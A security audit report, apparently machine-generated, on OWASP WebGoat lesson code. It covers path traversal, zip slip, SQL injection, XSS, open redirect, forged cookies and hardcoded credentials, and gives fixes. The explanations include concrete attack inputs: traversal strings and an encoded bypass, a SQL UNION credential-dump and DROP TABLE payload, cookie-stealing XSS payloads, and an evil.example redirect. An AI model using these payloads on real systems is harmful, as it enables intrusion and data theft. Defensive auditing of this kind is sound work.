### [MEDIUM] Unauthenticated disclosure of all user accounts and password hashes
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:50`
- **CWE**: CWE-200
- **Evidence**:
```java
  @GetMapping(
      path = {"access-control/users"},
      consumes = "application/json")
  @ResponseBody
  public ResponseEntity<List<DisplayUser>> usersService() {
    return ResponseEntity.ok(
        userRepository.findAllUsers().stream()
            .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
            .collect(Collectors.toList()));
  }
```
- **Explanation**: `usersService()` (and the equivalent `listUsers()` at line 34, which renders the same data into the `list_users` view) enumerates the entire user base and emits password material hashed with the constant `PASSWORD_SALT_SIMPLE` to any caller that sends `Accept`/`Content-Type: application/json`. There is no ownership or role check — only the `*-fix` variant enforces `isAdmin()`. An attacker harvests the full credential list offline; because the hashing salt is a fixed, source‑visible constant and no per‑user salt/KDF work factor is involved, the hashes can be attacked with pre‑computed/rainbow‑style cracking and reused against the login function, turning a read‑only access‑control flaw into account takeover.

### [LOW] Hardcoded password hashing salts used for credential protection
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:43`
- **CWE**: CWE-798
- **Evidence**:
```java
      displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
```
- **Explanation**: The credential protection material is a compile‑time constant (`PASSWORD_SALT_SIMPLE`, imported at line 8) shared by every user and every deployment, rather than a per‑user random salt. Since the constant ships in the source/jar and the resulting digests are returned to clients (lines 43, 57, 70), an attacker can build a single hash table and crack any user's password that matches it; identical passwords across accounts also become trivially detectable. Credential storage should use a slow, per‑user‑salted KDF (bcrypt/scrypt/Argon2/PBKDF2) and the digests should never be exposed in API responses.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [MEDIUM] Open Redirect via unvalidated `url` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:19`
- **CWE**: CWE-601
- **Evidence**:
```java
  @GetMapping("/OpenRedirect/realRedirect")
  public ModelAndView real(@RequestParam("url") String url) {
    // Intentionally vulnerable: no validation
    return new ModelAndView("redirect:" + url);
  }
```
- **Explanation**: The `url` request parameter is concatenated directly into Spring's `redirect:` view prefix without any validation, allow‑list check, or normalization, so the framework issues an HTTP 302 whose `Location` header is fully attacker controlled. An attacker can craft a link to a trusted origin, e.g. `https://target/OpenRedirect/realRedirect?url=https://evil.example/` (or `//evil.example/`, `https://target@evil.example/`), and the victim's browser is redirected to the attacker's site after landing on the legitimate domain. Because the redirect originates from a trusted host, it is highly effective for phishing (the user sees the real domain in the address bar before the hop), for bypassing allow‑lists that whitelist the redirecting origin, and for stealing OAuth/OIDC authorization codes or session tokens that are appended as query parameters to the entry URL and then leaked to the attacker-controlled destination. The endpoint requires no authentication and is reachable by any victim who clicks a single link, so the impact is credential/session theft and trust abuse. Mitigation: validate `url` against a strict allow‑list of hosts/paths or accept only a relative path (reject anything containing `//`, `\/`, a scheme, or an `@`), rather than passing user input into the redirect target.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

_No vulnerabilities found._

This file is only a thin Spring MVC controller: it delegates all processing (`super.execute(...)`, `super.getProfilePicture(...)`) to `ProfileUploadBase`, which is not part of the code shown. Nothing in the handler itself introduces a sink — the multipart filename is not used for path construction, no request data is used in a query/command/template, no secrets or crypto are present, and access is scoped to the authenticated principal via `@CurrentUsername` (no user-supplied identifier is accepted). Any weakness in this lesson would live in `ProfileUploadBase`, so it cannot be substantiated from the code provided.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [CRITICAL] Path traversal in uploaded file name allows arbitrary file write
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```java
    File uploadDirectory = cleanupAndCreateDirectoryForUser(username);

    try {
      var uploadedFile = new File(uploadDirectory, fullName);
      uploadedFile.createNewFile();
      FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: `fullName` is taken straight from the HTTP request and concatenated into a `File` path with no normalization, no rejection of `..`, `/`, `\`, or absolute paths, and no canonical-path containment check (the check in `attemptWasMade()` happens *after* the write, and only to decide the grading message). A request such as `fullName=../../../../../../tmp/pwned.jsp` (or an absolute value like `/home/webgoat/.ssh/authorized_keys`, `.../webapps/ROOT/shell.jsp`, or a cron/`.bashrc` path) makes `new File(uploadDirectory, fullName)` resolve outside `webgoat-home/PathTraversal/<user>/`, and the request body bytes are written verbatim to that location. Because the file content is fully attacker controlled, this is an arbitrary file-write primitive that leads to remote code execution (web shell in the application root, overwriting classpath/config files, SSH keys, startup scripts) and to destruction of other users' profile directories.

### [MEDIUM] Unsanitized username used to build path passed to recursive delete
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:70`
- **CWE**: CWE-22
- **Evidence**:
```java
  protected File cleanupAndCreateDirectoryForUser(String username) {
    var uploadDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
    if (uploadDirectory.exists()) {
      FileSystemUtils.deleteRecursively(uploadDirectory);
    }
```
- **Explanation**: The `username` value that reaches `execute()`/`cleanupAndCreateDirectoryForUser()` is never validated or canonicalized. Wherever a subclass binds this argument to user-controlled input (request parameter, JSON body field) instead of the authenticated principal, a value such as `../../someOtherUser` or an absolute-ish traversal payload makes `uploadDirectory` point at an arbitrary directory under (or escaping) `webGoatHomeDirectory`. `FileSystemUtils.deleteRecursively()` then wipes that directory before the file write — an unauthenticated/destructive path-traversal-to-arbitrary-file-deletion primitive (denial of service, deletion of other users' data or application state). The same unvalidated `username` is also used for directory listing/file read in `getProfilePictureAsBase64()` (line 103), which would allow reading directories outside the intended per-user folder if that argument ever becomes attacker controlled.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Path traversal via bypassable blacklist filter on user-supplied name
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22 (with CWE-20 improper input validation)
- **Evidence**:
```java
  public AttackResult uploadFileHandler(
      @RequestParam("uploadedFileFix") MultipartFile file,
      @RequestParam(value = "fullNameFix", required = false) String fullName,
      @CurrentUsername String username) {
    return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
  }
```
- **Explanation**: The “fixed” endpoint tries to neutralize traversal by deleting the literal substring `../` from the attacker-supplied `fullName` before it is passed to `ProfileUploadBase.execute(...)`, where it is used to build/store a filesystem path. A single-pass string blacklist is not a sanitizer and is trivially bypassed:

  * **Nested sequences** – the replacement is not re-applied, so an input such as `....//` (or `..../..//`) contains a `../` starting at offset 2; after the replacement the remaining characters collapse into a fresh `../`, i.e. `"....//".replace("../","") == "../"`. Any number of traversal levels can be smuggled this way.
  * **Alternate separators** – on Windows hosts (or when the value is later joined with `File`/`Paths`) a backslash is a valid separator, so `..\..\` passes the filter untouched, as does URL/encoding tricks if the value is later decoded, and absolute paths (`/etc/passwd`, `C:\...`) are never stripped at all.

  An authenticated user of the lesson can therefore escape the intended per-user directory and cause the application to write/overwrite files anywhere the WebGoat process has write access (e.g. dropping content into another user's directory, overwriting configuration/templates, or chaining with an upload of attacker-controlled content to achieve code execution), instead of being confined to their own profile path. The correct fix is not blacklist filtering but validating/canonicalizing the path: resolve the candidate path against the base directory and verify `path.normalize().startsWith(baseDir)` (or simply reject any name containing separators/`..` and use a strict allow-list such as `[A-Za-z ]+`), then use `Path.resolve()` with the already-authenticated `username` as the only directory component.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path traversal in `id` parameter — filter inspects the raw (undecoded) query string
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:93`
- **CWE**: CWE-22
- **Evidence**:
```java
    var queryParams = request.getQueryString();
    if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
      return ResponseEntity.badRequest()
          .body("Illegal characters are not allowed in the query params");
    }
    try {
      var id = request.getParameter("id");
      var catPicture =
          new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The blacklist is applied to `request.getQueryString()`, which returns the query string **exactly as sent by the client, undecoded**, while the value actually used to build the `File` comes from `request.getParameter("id")`, which the servlet container **URL-decodes**. An attacker simply percent-encodes the traversal sequences, e.g.
`GET /webgoat/PathTraversal/random-picture?id=%2e%2e%2f%2e%2e%2fpath-traversal-secret`
The literal substrings `..` and `/` never appear in the raw query string, so the check passes, but `getParameter()` yields `../../path-traversal-secret`, which is concatenated into `new File(catPicturesDirectory, id + ".jpg")` and resolved outside the intended `…/PathTraversal/cats` directory. Because the endpoint then returns the file bytes (and even the parent directory listing on the 404 path), this allows an authenticated user to read arbitrary `.jpg` files anywhere on the server filesystem that the JVM process can read (other tenants' uploads, planted secrets, etc.), i.e. unbounded arbitrary file read within the process' permissions. The correct fix is to validate/resolve the *decoded* value with `Path.normalize()`/`toRealPath()` and assert it stays inside the canonical base directory.

### [MEDIUM] Sensitive file disclosure: secret answer file served to any caller
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:103`
- **CWE**: CWE-200
- **Evidence**:
```java
      if (catPicture.getName().toLowerCase().contains("path-traversal-secret.jpg")) {
        return ResponseEntity.ok()
            .contentType(MediaType.parseMediaType(MediaType.IMAGE_JPEG_VALUE))
            .body(FileCopyUtils.copyToByteArray(catPicture));
      }
```
- **Explanation**: The handler performs no ownership/authorization check on the resolved file; it only looks at the *base name* of the traversed path. Combined with the traversal above (`id=%2e%2e%2f%2e%2e%2fpath-traversal-secret`), any user can retrieve the contents of `path-traversal-secret.jpg`, which is deliberately written by `initAssignment()` (line 71) into the WebGoat home directory and contains the lesson answer material. This is an unauthenticated-in-principle sensitive-data exposure: the secret lives inside a world-readable server directory and is reachable through a user-controlled file read with no per-user access control.

### [MEDIUM] Filesystem directory listing leaked in the 404 response
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:114`
- **CWE**: CWE-548
- **Evidence**:
```java
      return ResponseEntity.status(HttpStatus.NOT_FOUND)
          .location(new URI("/PathTraversal/random-picture?id=" + catPicture.getName()))
          .body(
              StringUtils.arrayToCommaDelimitedString(catPicture.getParentFile().listFiles())
                  .getBytes());
```
- **Explanation**: When the requested file does not exist, the server returns the **names of every file in the resolved parent directory**. Since the directory is attacker-controlled through the (bypassable) `id` parameter, an attacker can enumerate arbitrary directories on the server — e.g. request `id=../../../../..` to dump the WebGoat home directory and confirm the exact name/location of `path-traversal-secret.jpg` or other tenants' files, which then feeds directly back into the file-read primitive. This discloses internal filesystem structure that should never be exposed to clients.

### [LOW] Unsalted SHA-512 of the username used as a bearer "secret"
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:84`
- **CWE**: CWE-327
- **Evidence**:
```java
    public AttackResult execute(
        @RequestParam(value = "secret", required = false) String secret,
        @CurrentUsername String username) {
      if (Sha512DigestUtils.shaHex(username).equalsIgnoreCase(secret)) {
```
- **Explanation**: The "proof" accepted by `/PathTraversal/random` is a single, unsalted, fast SHA-512 hash of a value the client already knows (the user's own username). Such a digest is trivially reversible with rainbow/brute-force tables for any non-random username, so anyone who obtains a hash (from the file-read primitives above, logs, or another user's traffic) can recover the username and forge the `secret` parameter for other users. No per-user salt or secret key (HMAC) is used, so the value provides no authentication or integrity guarantee.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [CRITICAL] Zip Slip – arbitrary file write via crafted ZIP entry names
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79`
- **CWE**: CWE-22
- **Evidence**:
```java
      ZipFile zip = new ZipFile(uploadedZipFile.toFile());
      Enumeration<? extends ZipEntry> entries = zip.entries();
      while (entries.hasMoreElements()) {
        ZipEntry e = entries.nextElement();
        File f = new File(tmpZipDirectory.toFile(), e.getName());
        InputStream is = zip.getInputStream(e);
        Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
      }
```
- **Explanation**: The ZIP entry name (`e.getName()`) is taken directly from the attacker-supplied archive and concatenated into a destination `File` without any canonicalization or containment check. An entry named `../../../../tmp/evil.jsp`, `../../../root/.ssh/authorized_keys`, or an absolute-style relative path such as `..\..\Windows\...` escapes `tmpZipDirectory` and lets the authenticated attacker write arbitrary bytes (fully attacker-controlled archive content) to any location the JVM process can write to. Because `StandardCopyOption.REPLACE_EXISTING` is used, existing files are overwritten. Combined with a writable web/static directory, a JSP/class drop, SSH `authorized_keys`, cron jobs, or Spring `application.properties` this leads to remote code execution and full server compromise. The fix is to resolve the entry against the target directory and verify `targetPath.normalize().startsWith(tmpZipDirectory.normalize())` (and reject entries whose canonical path falls outside) before extracting.

### [HIGH] Path traversal / arbitrary file overwrite via user-controlled multipart filename
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72`
- **CWE**: CWE-22
- **Evidence**:
```java
      var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
      FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: `MultipartFile.getOriginalFilename()` is fully attacker-controlled (the `filename` parameter of the multipart request). It is used to build the destination path with `Path.resolve()` and the uploaded bytes are then written there. If the client sends `filename="../../../../tmp/pwned.zip"` (or, depending on `Path.resolve` semantics, an absolute value such as `/tmp/pwned.zip`, which replaces the base directory entirely), the write lands outside the temporary directory, allowing the attacker to create or overwrite arbitrary files (e.g. drop a secondary payload/`.jsp`, clobber configuration or startup scripts) with content of their choosing. Only a weak `.zip` suffix check on the same raw value is performed earlier (line 58), which does not constrain the path. The filename must be reduced to its base name (`Paths.get(name).getFileName()`) or replaced with a server-generated name, and the resolved path verified to stay inside `tmpZipDirectory`.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

## Security Review — `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java`

### [HIGH] Authentication bypass via forged, unsigned client-side cookie (CWE-347)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:73`
- **CWE**: CWE-347
- **Evidence**:
```java
      String authPassword = users.getOrDefault(lowerCasedUsername, "");
      if (!authPassword.isBlank() && authPassword.equals(password)) {
        String newCookieValue = EncDec.encode(lowerCasedUsername);
        Cookie newCookie = new Cookie(COOKIE_NAME, newCookieValue);
```
and the trust decision:
```java
      cookieUsername = EncDec.decode(cookieValue).toLowerCase();
...
      if (users.containsKey(cookieUsername)) {
        if (cookieUsername.equals(ATTACK_USERNAME)) {
          return success(this).build();
        }
```
- **Explanation**: The entire identity of the authenticated principal is carried in the `spoof_auth` cookie and is protected only by *reversible encoding* (`EncDec` applies key-less transformations such as Base64, URL/hex, ROT13/Caesar). There is no HMAC, signature, encryption key or server-side session store bound to the value, and the server performs **no** password re-verification in `cookieLoginFlow` — it simply decodes the cookie, checks that the name exists in `users`, and grants access (`success(this)` at line 97) — or, in a real deployment, any downstream authorization decision. An attacker can therefore mint a valid cookie for any account offline (`EncDec.encode("tom")`, ROT13/Base64 by hand, etc.) and replay it to `/SpoofCookie/login` with the cookie attached, bypassing the credential check entirely and obtaining the target user's session identity. This is a full authentication/identity-spoofing bypass (the same pattern is what enables the "spoof cookie" attack the lesson teaches, but the flaw is real in the code path shown).

### [MEDIUM] Hardcoded credentials and plaintext password comparison (CWE-798)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:37`
- **CWE**: CWE-798
- **Evidence**:
```java
  private static final Map<String, String> users =
      Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: Valid account credentials are embedded in the source in cleartext, including a privileged `admin` account (`admin`/`admin`). Anyone with read access to the repository, the compiled class files, or the constant pool can authenticate as `admin`. Additionally the verification (`authPassword.equals(password)`, line 72) is a non-constant-time plaintext string comparison, which additionally leaks password content through response timing and confirms valid usernames.

### [MEDIUM] Reflected cross-site scripting through unescaped cookie value / exception message in response body (CWE-79)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:101`
- **CWE**: CWE-79
- **Evidence**:
```java
      return failed(this)
            .feedback("spoofcookie.cookie-login")
            .output(String.format(COOKIE_INFO, cookieUsername, cookieValue))
            .build();
```
with
```java
        return failed(this).output(e.getMessage()).build();
```
and the template that is emitted as HTML:
```java
  private static final String COOKIE_INFO =
      "Cookie details for user %s:<br />" + COOKIE_NAME + "=%s";
```
- **Explanation**: `cookieValue` is taken verbatim from the attacker-controlled request header and interpolated into `AttackResult.output`, whose content is rendered as HTML by the assignment UI (the template deliberately contains `<br />`, proving no HTML escaping is applied anywhere in this path). A request carrying `Cookie: spoof_auth=<img src=x onerror=...>` is echoed back into the page and executes script in the victim's origin, allowing theft of the `spoof_auth` cookie / other session material and actions performed as the victim. Line 93 is the same weakness for the decoder's exception message, which can contain attacker-supplied data from the cookie (e.g. Base64 decoder diagnostics quoting the offending characters).

### [LOW] Authentication cookie set without `HttpOnly` or `SameSite` (CWE-1004)
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:74`
- **CWE**: CWE-1004
- **Evidence**:
```java
        Cookie newCookie = new Cookie(COOKIE_NAME, newCookieValue);
        newCookie.setPath("/WebGoat");
        newCookie.setSecure(true);
        response.addCookie(newCookie);
```
- **Explanation**: The cookie is the sole bearer of the authenticated identity, yet it is issued without `HttpOnly` (readable from `document.cookie`) and without a `SameSite` attribute (default `Lax` in modern browsers, but the application-level intent is unspecified here). Any XSS in the application (see the reflection issue above) immediately discloses the authentication token, and the absence of `SameSite=Strict`/`None` semantics permits the cookie to be attached to cross-site requests, enabling CSRF against this login/identity endpoint.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [HIGH] Reversible non‑cryptographic "encoding" used as the only protection for cookie data
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:25`
- **CWE**: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm) / CWE-325
- **Evidence**:
```
  public static String encode(final String value) {
    if (value == null) {
      return null;
    }

    String encoded = value.toLowerCase() + SALT;
    encoded = revert(encoded);
    encoded = hexEncode(encoded);
    return base64Encode(encoded);
  }
```
- **Explanation**: The class treats Base64 + Hex encoding plus a character reversal as a protection mechanism (it is used for the `Spoofcookie` lesson's cookie), but none of these steps involve a secret key or any cryptographic primitive. Every transformation is public, deterministic and trivially reversible, so the scheme is pure obfuscation:

  1. Base64‑decode → 2. Hex‑decode → 3. `new StringBuilder(s).reverse()` yields `value + SALT` in clear text — the entire plaintext of any issued token is disclosed to anyone holding one cookie.
  2'. The same steps also leak the `SALT`, because it is simply the trailing 10 alphabetic characters of the recovered string. Once the attacker has captured a single legitimate token (via network sniffing, logs, Referer leakage, XSS, or by decoding their own cookie), they can compute `base64(hex(reverse(V + SALT)))` for **any** arbitrary value `V`, i.e. mint cookies for another user name/role. Because there is no HMAC or signature over the payload, nothing detects the forged or modified value, so the cookie is accepted and the attacker obtains authentication/authorization spoofing (access control bypass) for the protected resource. A real implementation must use an authenticated cipher or sign the value (e.g. AES‑GCM with a key from a keystore, or an HMAC), not reversible string tricks.

### [MEDIUM] Protection "secret" derived from a non‑cryptographic PRNG
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:16`
- **CWE**: CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```
  private static final String SALT = RandomStringUtils.randomAlphabetic(10);
```
- **Explanation**: `RandomStringUtils.randomAlphabetic` is backed by `java.util.Random`, a linear congruential PRNG that is not cryptographically secure and whose state can be reconstructed from a handful of observed outputs. Using it to generate the only secret embedded in the tokens means the value is predictable in principle, and in practice it is a single process‑wide constant that is fully exposed inside every encoded cookie (as shown above), so it provides no secrecy at all. Any attacker able to observe/decode one token (or the app's PRNG output) can forge additional valid tokens indefinitely, since the "key" never rotates and is not held server‑side. A secret used for token protection must come from `SecureRandom`/an external key store and must never be derivable from the token itself.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [CRITICAL] SQL Injection via unsanitized `userid_6a` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
  public AttackResult injectableQuery(String accountName) {
    String query = "";
    try (Connection connection = dataSource.getConnection()) {
      boolean usedUnion = this.unionQueryChecker(accountName);
      query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";

      return executeSqlInjection(connection, query, usedUnion);
```
and the executed statement:
```java
    ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `userid_6a` request parameter is concatenated verbatim into a quoted SQL string literal that is then passed to `Statement.executeQuery()`. An attacker supplies input such as `Smith' union select userid,user_name,password,cookie,cookie,cookie,userid from user_system_data --` (the answer even spelled out in the comment on line 46) to break out of the literal and append arbitrary SQL. This allows reading arbitrary tables (credential hashes, cookies from `user_system_data`), and, depending on the DB account privileges, stacked statements/`UPDATE`/`DROP` or file access functions. The `unionQueryChecker()` regex on line 65 is not a control — it only selects a hint message and can trivially be bypassed or ignored, and `Statement` (not `PreparedStatement`) is used with no allow‑listing, so nothing prevents injection. Full authentication-bypass, data exfiltration and potential DB takeover result.

### [MEDIUM] Reflected user input and query echoed into HTML response (XSS / information disclosure)
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:59`
- **CWE**: CWE-79
- **Evidence**:
```java
      } catch (Exception e) {
        return failed(this)
            .output(this.getClass().getName() + " : " + e.getMessage() + YOUR_QUERY_WAS + query)
            .build();
      }
```
with
```java
  private static final String YOUR_QUERY_WAS = "<br> Your query was: ";
```
and the same reflection at lines 77, 90, 105 and 112 (`.output(... + query)`).
- **Explanation**: The attacker-controlled `accountName` is embedded into the constructed `query` string, which is then reflected back to the client inside `output` prefixed with an HTML `<br>` tag — proof that the value is rendered as markup in the lesson UI. Submitting a payload such as `Smith'><img src=x onerror=alert(document.cookie)>` (or a payload that triggers a SQL error path) causes the victim's browser to execute attacker JavaScript in the WebGoat origin, enabling session/cookie theft and actions as the authenticated user. In addition, raw JDBC/`SQLException` messages are returned (lines 59, 90), disclosing DB engine, version, table/column names and the internal query text, which greatly assists further exploitation.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [CRITICAL] SQL Injection via unsanitized `action_string` request parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
  @PostMapping("/SqlInjection/attack10")
  @ResponseBody
  public AttackResult completed(@RequestParam String action_string) {
    return injectableQueryAvailability(action_string);
  }

  protected AttackResult injectableQueryAvailability(String action) {
    StringBuilder output = new StringBuilder();
    String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";

    try (Connection connection = dataSource.getConnection()) {
      try {
        Statement statement =
            connection.createStatement(
                ResultSet.TYPE_SCROLL_INSENSITIVE, ResultSet.CONCUR_READ_ONLY);
        ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `action_string` request parameter is concatenated directly into a SQL `LIKE` clause and executed with a plain `Statement` (no `PreparedStatement`, no parameter binding, no allow‑listing). An attacker supplies a value that closes the `LIKE '%...%'` literal and appends arbitrary SQL, e.g. `' UNION SELECT ... --` or `'; DROP TABLE access_log; --`. Because the result set is rendered back to the user through `SqlInjectionLesson8.generateTable(results)`, this is an in‑band SQL injection: the attacker can read any table in the backing database (credentials, other users' data), and depending on the JDBC driver/permissions can also modify or destroy data (stacked statements / DDL). The `tableExists()` oracle also lets the attacker infer schema changes they cause. This is the intentional teaching flaw of the lesson, but it is a real, exploitable injection point in the running application.

### [MEDIUM] Reflected XSS: raw SQL exception message embedded in HTML response
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:79`
- **CWE**: CWE-79
- **Evidence**:
```java
        } catch (SQLException e) {
          if (tableExists(connection)) {
            return failed(this)
                .feedback("sql-injection.10.entries")
                .output(
                    "<span class='feedback-negative'>"
                        + e.getMessage()
                        + "</span><br>"
                        + output.toString())
                .build();
          } else {
```
- **Explanation**: The `output` string is intentionally treated as raw HTML (note the literal `<span class='feedback-negative'>` markup, which is rendered unescaped in the lesson UI). The exception message is concatenated into it without HTML/JS encoding. Database error messages for parse failures (e.g. H2's `Syntax error in SQL statement "SELECT * FROM ACCESS_LOG WHERE ACTION LIKE '%[*]%'"`) echo the offending fragment of the injected statement, which is entirely attacker‑controlled. A payload such as `%"><img src=x onerror=alert(document.cookie)>` or a crafted statement containing `<script>…</script>` is reflected into the response and executes in the victim's browser, enabling session cookie theft, CSRF-token harvesting, and actions performed as the logged-in user. The same unescaped `e.getMessage()` concatenation appears in the outer handler at line 91 (`"<span class='feedback-negative'>" + e.getMessage() + "</span>"`).

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection via string concatenation of `userid` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
    protected AttackResult injectableQuery(String login_count, String accountName) {
      String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: `login_count` is bound through a `PreparedStatement` placeholder, but `accountName` (taken directly from the `userid` request parameter at line 41/39) is concatenated into the SQL text before `prepareStatement()` is called. The attacker therefore controls a raw part of the query and can append arbitrary SQL, e.g. `userid=1 OR 1=1` (which is how the lesson is even intended to be solved), or `userid=0 UNION SELECT ...` to read any table/column visible to the DB user (other lesson data, credentials), or use comment truncation (`--`) to change the query semantics. The result set is dumped back to the caller via `SqlInjectionLesson5a.writeTable(...)` (line 75/83), so the injected query results are directly disclosed; `SQLException` messages are echoed as well (lines 100-105), which further aids blind-extraction/schema discovery. Impact: unauthorized read (and potentially write, depending on DB user privileges) of the backing database.

### [MEDIUM] Reflected XSS — unsanitized request data echoed into HTML response body
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:55`
- **CWE**: CWE-79
- **Evidence**:
```java
        } catch (Exception e) {
          return failed(this)
              .output(
                  "Could not parse: "
                      + login_count
                      + " to a number"
                      + "<br> Your query was: "
                      + queryString.replace("?", login_count))
              .build();
        }
```
- **Explanation**: On the parse-failure path `login_count` is echoed into the response **before** any numeric validation, and `queryString` (which embeds the attacker-supplied `userid` value) is echoed on every path (lines 82, 89, 97, 104, 113). The output strings are deliberately interpreted as markup — they embed `<br>` tags and an HTML table produced by `SqlInjectionLesson5a.writeTable(...)` — so the assignment output is rendered as HTML in the lesson UI. An attacker can craft a link such as `?userid=<img src=x onerror=...>` / `login_count=<svg onload=...>`; the payload is reflected into the victim's page and executes in the victim's WebGoat session origin, allowing session/lesson-state theft or forced actions against the application.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [CRITICAL] SQL Injection via string concatenation in query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:50`
- **CWE**: CWE-89
- **Evidence**:
```java
      String query =
          "SELECT * FROM employees WHERE last_name = '"
              + name
              + "' AND auth_tan = '"
              + auth_tan
              + "'";

      try (Connection connection = dataSource.getConnection()) {
        try {
          Statement statement =
              connection.createStatement(
                  ResultSet.TYPE_SCROLL_INSENSITIVE, ResultSet.CONCUR_UPDATABLE);
          log(connection, query);
          ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into the SQL statement with no parameter binding or sanitization, and the result is executed with `Statement.executeQuery`. An attacker fully controls the query text: e.g. `name=' OR '1'='1` bypasses the `auth_tan` check and returns multiple employee rows, and `name=x' UNION SELECT ...` (or HSQLDB equivalents such as `INFORMATION_SCHEMA` queries) lets the attacker read arbitrary tables/columns — credentials, other users' data — which are then rendered back into the HTTP response by `generateTable`. Because the connection is a real DB connection, this also enables destructive/privileged statements supported by the driver and full database disclosure.

### [MEDIUM] Reflected XSS – unencoded exception message in HTTP response
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:89`
- **CWE**: CWE-79
- **Evidence**:
```java
        } catch (SQLException e) {
          return failed(this)
              .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
              .build();
        }

      } catch (Exception e) {
        return failed(this)
            .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
            .build();
      }
```
- **Explanation**: The `output` field is rendered as raw HTML by the lesson UI (the code itself injects a `<span>` tag). The JDBC/grammar exception message is produced by the database from the attacker-controlled query text and typically echoes the offending token (e.g. `unexpected token: <input>`). Since the attacker controls `name`/`auth_tan`, they can force a parse error whose message contains arbitrary markup such as `<img src=x onerror=alert(1)>`, which is then executed in the victim's browser (session/lesson-token theft, actions as the logged-in user). The same unescaped-output pattern exists at line 95.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [CRITICAL] SQL Injection via unsanitized `name` and `auth_tan` request parameters
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50`
- **CWE**: CWE-89
